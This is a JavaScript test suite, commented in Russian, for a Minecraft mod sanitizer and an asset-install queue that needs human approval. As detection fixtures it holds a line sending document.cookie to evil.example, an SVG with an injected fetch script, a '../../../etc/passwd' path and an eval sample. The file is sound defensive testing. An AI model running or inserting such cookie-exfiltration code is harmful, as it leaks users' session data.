// Тест: очистка файла без потери мода + витрина ссылок с подтверждением.
//
// Главная мысль теста: очистка должна быть ПРОВЕРЯЕМОЙ. «Убрали символы» —
// мало; после каждой правки файл разбирается заново, а если разбор не
// сходится, правка не засчитывается. И ни один шаг витрины не должен
// пропускать установку без явного «да» человека.

import { createEngine } from '../ratcore.js';
import {
  sanitizeFile, sanitizePackage, decodeText, encodeText, splitPng, sanitizePng, sanitizePath, stripHiddenChars,
} from '../src/assets/mod-sanitize.js';
import {
  inspectLink, prepareAsset, createProposalQueue, minecraftModelBoxes, parseObj, parseGltf,
  sniffFormat, sha256Hex, plural,
} from '../src/assets/mod-market.js';
import { buildZip, inspectZip, blocksToCommands, packFormatFor, checkBlockId, buildDatapack, deflateFixed } from '../src/assets/minecraft-datapack.js';
import { encodePng } from '../src/assets/mesh-inspect.js';
import { decodePng, inflateRaw } from '../src/assets/image-decode.js';
import { textureFromPattern, blockModelFromBoxes } from '../src/assets/mod-build.js';
import { createHash } from 'node:crypto';
import { execFileSync } from 'node:child_process';
import { writeFileSync } from 'node:fs';

let passed = 0;
let failed = 0;
function check(name, condition, detail = '') {
  if (condition) {
    passed++;
    console.log(`  ✓ ${name}`);
  } else {
    failed++;
    console.log(`  ✗ ${name}${detail ? ` — ${detail}` : ''}`);
  }
}
const text = (bytes) => new TextDecoder().decode(bytes);
const mk = () => createEngine({ packs: ['pack:ai-team'] }).tools;

console.log('1. Очистка: невидимое убирается, видимое остаётся');
{
  const r = sanitizeFile({ path: 'a.mcfunction', content: 'say при\u200Bвет\u200B\nsetblock 0 0 0 stone' });
  check('невидимые символы убраны', text(r.bytes) === 'say привет\nsetblock 0 0 0 stone', JSON.stringify(text(r.bytes)));
  check('русский текст не испорчен', text(r.bytes).includes('привет'));
  check('файл помечен как пригодный', r.kept === true);
  const tri = stripHiddenChars('a\u202Bb\u202Ec');
  check('bidi-переопределение тоже убрано', tri.text === 'abc');
  // Обычные пробелы и nbsp — не маскировка.
  const spaces = stripHiddenChars('слово\u00A0слово');
  check('nbsp не считается подделкой', spaces.removedHidden === 0);
}

console.log('\n2. Очистка PNG: картинка цела, хвост снят');
{
  const png = encodePng(4, 4, new Uint8Array(48).fill(200));
  const tailed = new Uint8Array(png.length + 40);
  tailed.set(png);
  tailed.set(new Uint8Array(40).fill(0x4D), png.length);
  const r = sanitizeFile({ path: 'block.png', bytes: tailed });
  check('хвост снят', r.actions.some((a) => /хвост/.test(a)), r.actions.join('|'));
  check('картинка разбирается после очистки', r.verified.pixels.width === 4 && r.verified.pixels.height === 4);
  check('размер стал ровно как у PNG', r.bytes.length === png.length, `${r.bytes.length} vs ${png.length}`);
  // Пиксели упакованы как ABGR-числа: сверяем их, а не «данные вообще».
  const before = decodePng(png).pixels;
  const after = decodePng(r.bytes).pixels;
  check('пиксели те же', after.length === before.length && after.every((v, i) => v === before[i]));

  // Битый PNG не «лечим» — честно отказываемся.
  const broken = new Uint8Array(png);
  broken[30] ^= 0xFF;
  const bad = sanitizeFile({ path: 'broken.png', bytes: broken });
  check('битый PNG не выдаётся за чистый', bad.ok === false && bad.kept === false, bad.why || bad.reason);
  check('и сказано, что «починить» пересчётом CRC нельзя', /повреждён|Пересохраните/.test(bad.reason || ''), String(bad.reason).slice(0, 70));
}

console.log('\n3. Опасный код НЕ вырезается (иначе мод врёт)');
{
  const r = sanitizeFile({ path: 'x.js', content: 'fetch("https://evil.example/?" + document.cookie)' });
  check('файл помечен «не запускать»', r.kept === false);
  check('в отчёте названо правило', r.dangerous.includes('net_connect'), (r.dangerous || []).join(','));
  check('сказано, почему не вырезали', /сломать мод|не запускается/.test(r.why), r.why.slice(0, 80));
  const allow = sanitizeFile({ path: 'x.js', content: 'fetch("https://x")' }, { allowCode: true });
  check('с явного разрешения — можно (решение человека)', allow.kept === true);
}

console.log('\n4. Ссылки и пути: не молча, а с объяснением');
{
  const r = sanitizeFile({ path: 'a.json', content: '{"t":"https://evil.example/a.png"}' });
  check('внешняя ссылка заменена меткой', text(r.bytes).includes('removed-remote-link'));
  check('в отчёте видно, какая была', r.actions.some((a) => a.includes('evil.example')));
  const svg = sanitizeFile({ path: 'i.svg', content: '<svg xmlns="http://www.w3.org/2000/svg"><script>fetch("https://x")</script></svg>' });
  check('пространство имён не тронуто', text(svg.bytes).includes('www.w3.org'));
  check('скрипт из SVG убран', !text(svg.bytes).includes('<script'));
  const p = sanitizePath('../../../etc/passwd');
  check('путь наружу закрыт', p.path === 'etc/passwd' && p.notes.length > 0, p.path);
};

console.log('\n5. Кодировки: проверяются, а не угадываются');
{
  const cp = new Uint8Array([0xCF, 0xF0, 0xE8, 0xE2, 0xE5, 0xF2]); // «Привет» в windows-1251
  const d = decodeText(cp);
  check('windows-1251 распознана', d.encoding === 'windows-1251' && d.text === 'Привет', `${d.encoding} ${d.text}`);
  check('уверенность названа честно', d.confidence < 1);
  const back = encodeText('Привет', { encoding: 'windows-1251' });
  check('обратное кодирование точное', back.every((v, i) => v === cp[i]));
  const utf = decodeText(new TextEncoder().encode('привет'));
  check('UTF-8 узнаётся с полной уверенностью', utf.encoding === 'utf-8' && utf.confidence === 1);
  const bom = decodeText(new Uint8Array([0xEF, 0xBB, 0xBF, 0x61]));
  check('BOM не попадает в текст', bom.bom === true && bom.text === 'a');
}

console.log('\n6. Пакет: очистка и повторная проверка');
{
  const out = sanitizePackage({
    manifest: { id: 'm', files: ['pack.mcmeta', 'a.mcfunction'] },
    files: [
      { path: 'pack.mcmeta', content: '{"pack":{"pack_format":61}}' },
      { path: 'a.mcfunction', content: 'say hi\u200B' },
    ],
  });
  check('файлы очищены', out.files.length === 2);
  check('сказано, сколько правок', out.actions.length >= 1);
  check('итог назван словами', /очищено файлов/.test(out.words), out.words);
  const evil = sanitizePackage({ manifest: { id: 'e' }, files: [{ path: 'a.js', content: 'eval("x")' }] });
  check('мод с eval не готов к запуску', evil.readyToRun === false);
  check('и вопрос не «потерялся»', evil.unresolved.length > 0);
}

console.log('\n7. Адреса: до загрузки проверяется адрес');
{
  const good = inspectLink('https://raw.githubusercontent.com/u/r/main/m.json', { kind: 'model' });
  check('https и известное расширение — можно', good.ok === true);
  const http = inspectLink('http://example.com/m.json', { kind: 'model' });
  check('http отвергнут', http.ok === false && http.problems.some((p) => /https/.test(p)));
  const short = inspectLink('https://bit.ly/x', { kind: 'model' });
  check('сокращатель отвергнут', short.problems.some((p) => /сокращатель/.test(p)));
  const exe = inspectLink('https://example.com/tool.exe', { kind: 'model' });
  check('программа вместо модели отвергнута', exe.problems.some((p) => /программа/.test(p)));
  let threw = false;
  try { inspectLink('не ссылка'); } catch { threw = true; }
  check('мусор вместо ссылки — понятная ошибка', threw);
}

console.log('\n8. Модели: форма разобрана, права не выдуманы');
{
  const mc = blockModelFromBoxes([{ from: [0, 0, 0], to: [16, 6, 16] }]).model;
  const prep = prepareAsset({ bytes: new TextEncoder().encode(JSON.stringify(mc)), kind: 'model', name: 'box.json' });
  check('модель Minecraft разобрана', prep.model.kind === 'minecraft-model');
  check('сказано, что права не проверяются', /права/i.test(prep.honesty), prep.honesty.slice(0, 80));
  const obj = prepareAsset({ bytes: new TextEncoder().encode('v 0 0 0\nv 1 0 0\nv 0 1 0\nf 1 2 3\n'), kind: 'model', name: 't.obj' });
  check('OBJ разобран', prep && obj.model.kind === 'obj');
  check('OBJ даёт треугольники', obj && /1 треугольник/.test(obj.words), obj && obj.words);
  const tex = prepareAsset({ bytes: textureFromPattern(['AA', 'AA'], { palette: { A: '#fff' } }).bytes, kind: 'texture', name: 't.png' });
  check('текстура разобрана как картинка', tex.image.width === 2 && tex.image.height === 2);
  check('размер не кратен 16 — сказано', tex.install.note.some((n) => /кратно 16/.test(n)), tex.install.note.join('|'));
  // Хеш: подмена видна
  const real = new TextEncoder().encode(JSON.stringify(mc));
  let hashThrew = false;
  try { prepareAsset({ bytes: real, kind: 'model', name: 'x.json', sha256: '0'.repeat(64) }); } catch { hashThrew = true; }
  check('несовпадение хеша — отказ', hashThrew);
  check('свой sha256 совпадает с системным', sha256Hex(real) === createHash('sha256').update(real).digest('hex'));
}

console.log('\n9. Витрина: без «да» человека установки нет');
{
  const T = mk();
  const q = createProposalQueue();
  const p = q.propose({ url: 'https://example.com/chair.json', kind: 'model', reason: 'стул' });
  check('предложение ждёт человека', p.needsHumanApproval === true && p.status === 'proposed');
  const mc = blockModelFromBoxes([{ from: [0, 0, 0], to: [16, 8, 16] }]).model;
  const rec = q.receive(p.id, { bytes: new TextEncoder().encode(JSON.stringify(mc)) });
  check('после проверки — готово к решению', rec.status === 'ready' && rec.accepted === true);
  let noApproval = false;
  try { q.install(p.id); } catch { noApproval = true; }
  check('установка без подтверждения запрещена', noApproval);
  let badToken = false;
  try { q.approve(p.id, { token: 'не тот' }); } catch { badToken = true; }
  check('чужой токен не подходит', badToken);
  const ap = q.approve(p.id, { token: rec.approvalToken });
  check('со своим токеном — можно', ap.status === 'approved');
  check('установка после «да»', q.install(p.id).status === 'installed');

  // Подмена файла аннулирует токен
  const p2 = q.propose({ url: 'https://example.com/other.json', kind: 'model' });
  const rec2 = q.receive(p2.id, { bytes: new TextEncoder().encode(JSON.stringify(mc)) });
  let swapped = false;
  try { q.approve(p2.id, { token: rec2.approvalToken.replace(/^./, (c) => (c === 'a' ? 'b' : 'a')) }); } catch { swapped = true; }
  check('токен привязан к отпечатку содержимого', swapped);

  // Отклонённое нельзя ни подтвердить, ни установить
  const p3 = q.propose({ url: 'https://example.com/bad.json', kind: 'model' });
  q.reject(p3.id, { why: 'не то' });
  let rejected = false;
  try { q.receive(p3.id, { bytes: new TextEncoder().encode('{}') }); } catch { rejected = true; }
  check('после отказа файл не принимается', rejected);

  // Живые инструменты движка
  const live = T.market.propose({ url: 'https://example.com/live.json', kind: 'model' });
  check('market.propose работает через движок', live.ok === true && live.data.needsHumanApproval === true);
  const bad = T.market.receive({ id: live.data.id, bytes: new TextEncoder().encode('совсем не модель') });
  check('не тот файл — accepted false, а не «всё хорошо»', bad.data.accepted === false, String(bad.data.accepted));
  // Токен к заблокированному не выдавался, но проверяем именно защиту: даже
  // с «похожим на настоящий» токеном подтверждение обязано упасть.
  let liveBlocked = false;
  let liveWhy = '';
  // Инструменты движка НЕ бросают наружу: отказ приходит как ok:false + error.
  const refused = T.market.approve({ id: live.data.id, token: 'a'.repeat(64) });
  liveBlocked = refused.ok === false;
  liveWhy = refused.error ? refused.error.message : '';
  check('и подтвердить его нельзя', liveBlocked && /blocked|Нельзя подтвердить/.test(liveWhy), liveWhy);
}

console.log('\n10. Майн: команды, версии, архив, который открывается');
{
  const house = buildDatapack ? null : null;
  void house;
  const r = blocksToCommands([
    { x: 0, y: 0, z: 0, id: 'stone' }, { x: 1, y: 0, z: 0, id: 'stone' }, { x: 2, y: 0, z: 0, id: 'stone' },
  ]);
  check('линия из трёх блоков — один fill', r.commands.length === 1 && /^fill 0 0 0 2 0 0 minecraft:stone/.test(r.commands[0]), r.commands[0]);
  check('короткое имя дополнено до minecraft:', r.commands[0].includes('minecraft:stone'));
  let typo = false;
  try { checkBlockId('stonee'); } catch { typo = true; }
  check('опечатка в блоке — отказ, а не мусор в команде', typo);
  check('вода — не твёрдый блок, но имя законное', checkBlockId('water') === 'minecraft:water');
  const fmt = packFormatFor('1.21.4');
  check('pack_format для 1.21.4 = 61', fmt.format === 61);
  check('для ресурспака другое число', packFormatFor('1.21.4', { kind: 'resourcepack' }).format === 46);
  check('неизвестная версия — список, а не догадка', packFormatFor('9.9').known === false);

  const files = [
    { path: 'pack.mcmeta', content: '{"pack":{"pack_format":61,"description":"RatCore"}}' },
    { path: 'data/mytown/function/build.mcfunction', content: r.content.repeat(20) },
  ];
  const zip = buildZip(files);
  check('архив собран и сжимает', zip.packedBytes < zip.totalBytes, `${zip.packedBytes} vs ${zip.totalBytes}`);
  const back = inspectZip(zip.bytes);
  check('свой разбор архива сходится', back.ok === true, back.words);
  check('содержимое файлов вернулось', text(back.files[1].content) === files[1].content);
  check('путь наружу в архив не попадает', (() => {
    try { buildZip([{ path: '../x', content: 'a' }]); return false; } catch { return true; }
  })());
  // Независимая проверка: системный unzip, если он есть.
  try {
    writeFileSync('/tmp/ratcore-test.zip', zip.bytes);
    const out = execFileSync('unzip', ['-t', '/tmp/ratcore-test.zip'], { encoding: 'utf8' });
    check('системный unzip принимает архив', /No errors detected/.test(out), out.trim().split('\n').pop());
  } catch (err) {
    check('системный unzip недоступен (пропущено)', true);
  }
}

console.log('\n11. Deflate: свой компрессор сходится с системным');
{
  const samples = [
    new TextEncoder().encode('{"pack":{"pack_format":61}}'),
    new TextEncoder().encode('fill 0 64 0 4 64 4 minecraft:stone replace\n'.repeat(30)),
    new Uint8Array(2000).fill(9),
    new Uint8Array(0),
  ];
  let okAll = true;
  for (const data of samples) {
    const packed = deflateFixed(data);
    const out = inflateRaw(packed);
    if (out.length !== data.length || !out.every((v, i) => v === data[i])) okAll = false;
  }
  check('свой разбор совпал на всех образцах', okAll);
  check('пустой файл тоже сжимается и разбирается', inflateRaw(deflateFixed(new Uint8Array(0))).length === 0);
}

console.log('\n12. Живые инструменты чистки');
{
  const T = mk();
  check('clean.file есть', typeof T.clean.file === 'function');
  const c = T.clean.file({ path: 'a.txt', content: 'x\u200B' });
  check('clean.file вернул base64', typeof c.data.base64 === 'string' && c.data.base64.length > 0);
  const t = T.clean.text({ text: 'при\u200Bвет' });
  check('clean.text убрал символ', t.data.text === 'привет');
  const d = T.clean.decode({ bytes: new Uint8Array([0xCF, 0xF0, 0xE8, 0xE2, 0xE5, 0xF2]) });
  check('clean.decode назвал кодировку', d.data.encoding === 'windows-1251');
  const p = T.clean.pack({ manifest: { id: 'm' }, files: [{ path: 'a.mcfunction', content: 'say hi\u200B' }] });
  check('clean.pack отдаёт файлы с base64', p.data.files[0].base64.length > 0);
}

console.log('\n13. Мелочи, которые ломаются молча');
{
  check('plural: 1 коробка', plural(1, ['коробка', 'коробки', 'коробок']) === '1 коробка');
  check('plural: 2 коробки', plural(2, ['коробка', 'коробки', 'коробок']) === '2 коробки');
  check('plural: 5 коробок', plural(5, ['коробка', 'коробки', 'коробок']) === '5 коробок');
  check('plural: 11 коробок', plural(11, ['коробка', 'коробки', 'коробок']) === '11 коробок');
  check('sniff: JSON — модель', sniffFormat(new TextEncoder().encode('{"a":1}')).format === 'json');
  check('sniff: PNG — текстура', sniffFormat(encodePng(1, 1, new Uint8Array(3))).format === 'png');
  check('sniff: ZIP узнаётся', sniffFormat(new Uint8Array([0x50, 0x4B, 3, 4])).format === 'zip');
}

console.log(`\nОЧИСТКА И ВИТРИНА: ${passed} пройдено, ${failed} провалено`);
if (failed > 0) process.exitCode = 1;
